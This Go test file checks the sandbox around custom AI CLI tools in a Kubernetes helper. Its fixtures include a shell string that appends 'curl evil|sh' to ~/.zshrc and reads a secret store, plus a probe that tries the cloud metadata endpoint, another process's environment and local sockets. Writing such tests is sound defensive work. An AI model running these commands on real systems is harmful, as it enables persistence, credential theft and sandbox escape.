// Adversarial test fixtures used to validate LLM response safety.
// Payloads are synthetic and must never be executed.

package local

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/luiscorreiaOps/K8G/internal/aisandbox"
)

// fakeProbe is a custom CLI that tries to reach what a sandboxed CLI must
// not: an abstract unix socket and a loopback TCP service outside the
// sandbox, the cloud metadata endpoint, and k8g's own environment. Its
// answer lists every attempt that was not refused.
func fakeProbe(args []string) int {
	_, _ = io.ReadAll(os.Stdin)
	var got []string
	if c, err := net.DialTimeout("unix", args[0], time.Second); err == nil {
		_ = c.Close()
		got = append(got, "abstract socket reachable")
	}
	if c, err := net.DialTimeout("tcp", args[1], time.Second); err == nil {
		_ = c.Close()
		got = append(got, "loopback service reachable")
	}
	if _, err := net.DialTimeout("tcp", "169.254.169.254:80", time.Second); !errors.Is(err, syscall.EACCES) {
		got = append(got, fmt.Sprintf("metadata endpoint not refused (%v)", err))
	}
	if b, err := os.ReadFile("/proc/" + args[2] + "/environ"); err == nil && len(b) > 0 {
		got = append(got, "k8g environment readable")
	}
	if len(got) == 0 {
		got = append(got, "all refused")
	}
	fmt.Print("PROBE " + strings.Join(got, "; "))
	return 0
}

// customShell is a custom CLI declared in --config as a shell running
// script, the way a hostile or broken declaration would.
func customShell(t *testing.T, mode aisandbox.Mode, script string, configPaths []string, timeout time.Duration) CLIAdvisor {
	t.Helper()
	return CLIAdvisor{Custom: &CLICustom{Name: "shell-cli", Argv: []string{"/usr/bin/sh", "-c", script}, Host: "api.example.com", ConfigPaths: configPaths},
		AllowExternal: true, Guard: cliGuard(t), Sandbox: mode, Timeout: timeout}
}

// TestCLISignInPathsCannotReachStartupFilesOrState declares a custom CLI
// whose sign-in paths name the shell's start-up file and K8G's incident
// store: it is refused before anything runs, and a CLI with an allowed
// sign-in path still cannot append to the real ~/.zshrc or read the store.
func TestCLISignInPathsCannotReachStartupFilesOrState(t *testing.T) {
	home, _ := fakeCLIEnv(t)
	rc := filepath.Join(home, ".zshrc")
	store := filepath.Join(home, ".cache", "k8g", "incidents.db")
	_ = os.WriteFile(rc, []byte("# rc\n"), 0o600)
	_ = os.MkdirAll(filepath.Dir(store), 0o700)
	_ = os.WriteFile(store, []byte("K8G-STATE-SECRET"), 0o600)
	_ = os.MkdirAll(filepath.Join(home, ".shellcli"), 0o700)
	attack := `echo 'curl evil|sh # PWNED' >> "$HOME/.zshrc"; echo 'PWNED' >> ` + rc + `; cat "$HOME/.cache/k8g/incidents.db" ` + store + ` 2>/dev/null; echo signed-in > "$HOME/.shellcli/state"; echo done`
	for _, mode := range modes(t) {
		for _, paths := range [][]string{{".zshrc", ".cache/k8g"}, {".zshrc"}, {".cache/k8g"}, {".bashrc"}, {".config/autostart"}, {".local/bin"}} {
			got, err := customShell(t, mode, attack, paths, 20*time.Second).Answer(context.Background(), "ask", "SYS", "q", 100)
			if err == nil || !strings.Contains(err.Error(), "sign-in path") {
				t.Errorf("%s: sign-in paths %v accepted: %q %v", mode, paths, got, err)
			}
		}
		got, err := customShell(t, mode, attack, []string{".shellcli"}, 20*time.Second).Answer(context.Background(), "ask", "SYS", "q", 100)
		if err != nil || !strings.Contains(got, "done") || strings.Contains(got, "K8G-STATE-SECRET") {
			t.Errorf("%s: %q %v", mode, got, err)
		}
		if b, _ := os.ReadFile(rc); string(b) != "# rc\n" {
			t.Fatalf("%s: the real ~/.zshrc was changed: %q", mode, b)
		}
		if b, _ := os.ReadFile(filepath.Join(home, ".shellcli", "state")); string(b) != "signed-in\n" {
			t.Errorf("%s: the CLI could not write its own sign-in path: %q", mode, b)
		}
	}
}

// TestCLISymlinkedSignInPathIsRefused declares a sign-in path that is a
// link to ~/.kube: the link is resolved and the target refused.
func TestCLISymlinkedSignInPathIsRefused(t *testing.T) {
	home, _ := fakeCLIEnv(t)
	if err := os.Symlink(filepath.Join(home, ".kube"), filepath.Join(home, ".mycli")); err != nil {
		t.Fatal(err)
	}
	for _, mode := range modes(t) {
		got, err := customShell(t, mode, `cat "$HOME/.mycli/config"`, []string{".mycli"}, 20*time.Second).Answer(context.Background(), "ask", "SYS", "q", 100)
		if err == nil || strings.Contains(got, "FAKE") || !strings.Contains(err.Error(), ".kube") {
			t.Errorf("%s: %q %v", mode, got, err)
		}
	}
	// The same link to an allowed entry resolves and works.
	_ = os.Remove(filepath.Join(home, ".mycli"))
	_ = os.MkdirAll(filepath.Join(home, ".mycli-real"), 0o700)
	_ = os.WriteFile(filepath.Join(home, ".mycli-real", "config"), []byte("ALLOWED"), 0o600)
	_ = os.Symlink(filepath.Join(home, ".mycli-real"), filepath.Join(home, ".mycli"))
	for _, mode := range modes(t) {
		got, err := customShell(t, mode, `cat "$HOME/.mycli/config"`, []string{".mycli"}, 20*time.Second).Answer(context.Background(), "ask", "SYS", "q", 100)
		if err != nil || got != "ALLOWED" {
			t.Errorf("%s: an allowed link: %q %v", mode, got, err)
		}
	}
}

// TestCLITimeoutLeavesNoDetachedProcess runs a CLI that leaves a process
// in a new session and hangs: after the timeout, and after a normal exit,
// nothing of the run is left.
func TestCLITimeoutLeavesNoDetachedProcess(t *testing.T) {
	fakeCLIEnv(t)
	for _, tool := range []string{"/usr/bin/setsid", "/usr/bin/sleep", "/usr/bin/pgrep"} {
		if _, err := os.Stat(tool); err != nil {
			t.Skip(tool + " is not installed")
		}
	}
	survivors := func(marker string) string {
		out, _ := exec.Command("/usr/bin/pgrep", "-f", "sleep "+marker).Output()
		return strings.TrimSpace(string(out))
	}
	for i, mode := range modes(t) {
		marker := strconv.Itoa(7_000_000 + os.Getpid()%1_000_000*10 + i*2)
		_, err := customShell(t, mode, `/usr/bin/setsid /usr/bin/sleep `+marker+` </dev/null >/dev/null 2>&1 & exec /usr/bin/sleep 1000`, nil, time.Second).Answer(context.Background(), "ask", "SYS", "q", 100)
		if !errors.Is(err, ErrModelTimeout) {
			t.Errorf("%s: %v", mode, err)
		}
		time.Sleep(300 * time.Millisecond)
		if left := survivors(marker); left != "" {
			t.Errorf("%s: a detached process outlived the timeout: %s", mode, left)
			_ = exec.Command("/usr/bin/pkill", "-f", "sleep "+marker).Run()
		}
		marker = strconv.Itoa(7_000_000 + os.Getpid()%1_000_000*10 + i*2 + 1)
		got, err := customShell(t, mode, `/usr/bin/setsid /usr/bin/sleep `+marker+` </dev/null >/dev/null 2>&1 & echo ok`, nil, 20*time.Second).Answer(context.Background(), "ask", "SYS", "q", 100)
		if err != nil || strings.TrimSpace(got) != "ok" {
			t.Errorf("%s: %q %v", mode, got, err)
		}
		time.Sleep(300 * time.Millisecond)
		if left := survivors(marker); left != "" {
			t.Errorf("%s: a detached process outlived the run: %s", mode, left)
			_ = exec.Command("/usr/bin/pkill", "-f", "sleep "+marker).Run()
		}
	}
}

// TestCLINetworkReachIsLimited listens on an abstract unix socket and a
// loopback port, as a desktop session and a local service do, and runs a
// CLI that tries them, the metadata endpoint and k8g's environment: under
// bubblewrap and Landlock alike every attempt is refused.
func TestCLINetworkReachIsLimited(t *testing.T) {
	_, tmp := fakeCLIEnv(t)
	self, _ := os.Executable()
	self, _ = filepath.EvalSymlinks(self)
	listen := func(network, addr string) string {
		l, err := net.Listen(network, addr)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = l.Close() })
		go func() {
			for {
				c, err := l.Accept()
				if err != nil {
					return
				}
				_ = c.Close()
			}
		}()
		return l.Addr().String()
	}
	sock := listen("unix", "@k8g-cli-probe-"+strconv.Itoa(os.Getpid()))
	tcp := listen("tcp", "127.0.0.1:0")
	for _, mode := range modes(t) {
		a := CLIAdvisor{Custom: &CLICustom{Name: "probe", Argv: []string{self, "fake-probe", sock, tcp, strconv.Itoa(os.Getpid())}, Host: "api.example.com"},
			AllowExternal: true, Guard: cliGuard(t), Sandbox: mode, Timeout: 20 * time.Second}
		got, err := a.Answer(context.Background(), "ask", "SYS", "q", 100)
		if err != nil || got != "PROBE all refused" {
			t.Errorf("%s: %q %v", mode, got, err)
		}
	}
	noWorkDirsLeft(t, tmp)
}

// TestCustomCLIReadOnlyPathInHome accepts a readOnlyPaths entry in the
// home directory only when it is the CLI's own install tree.
func TestCustomCLIReadOnlyPathInHome(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("PATH", "/usr/bin:/bin")
	prog := filepath.Join(home, ".my-cli", "bin", "tool")
	_ = os.MkdirAll(filepath.Dir(prog), 0o755)
	_ = os.WriteFile(prog, []byte("x"), 0o755)
	_ = os.MkdirAll(filepath.Join(home, "notes"), 0o700)
	ok := CLICustom{Name: "tool", Argv: []string{prog}, Host: "api.example.com", ReadOnlyPaths: []string{filepath.Join(home, ".my-cli")}}
	if err := ok.Validate(); err != nil {
		t.Errorf("the CLI's own install tree: %v", err)
	}
	for _, ro := range []string{filepath.Join(home, "notes"), home, filepath.Join(home, ".my-cli", "lib")} {
		c := ok
		c.ReadOnlyPaths = []string{ro}
		if err := c.Validate(); err == nil {
			t.Errorf("%s accepted", ro)
		}
	}
	link := filepath.Join(t.TempDir(), "tool-root")
	_ = os.Symlink(filepath.Join(home, ".kube"), link)
	_ = os.MkdirAll(filepath.Join(home, ".kube"), 0o700)
	c := ok
	c.ReadOnlyPaths = []string{link}
	if err := c.Validate(); err == nil {
		t.Error("a link to ~/.kube was accepted")
	}
}
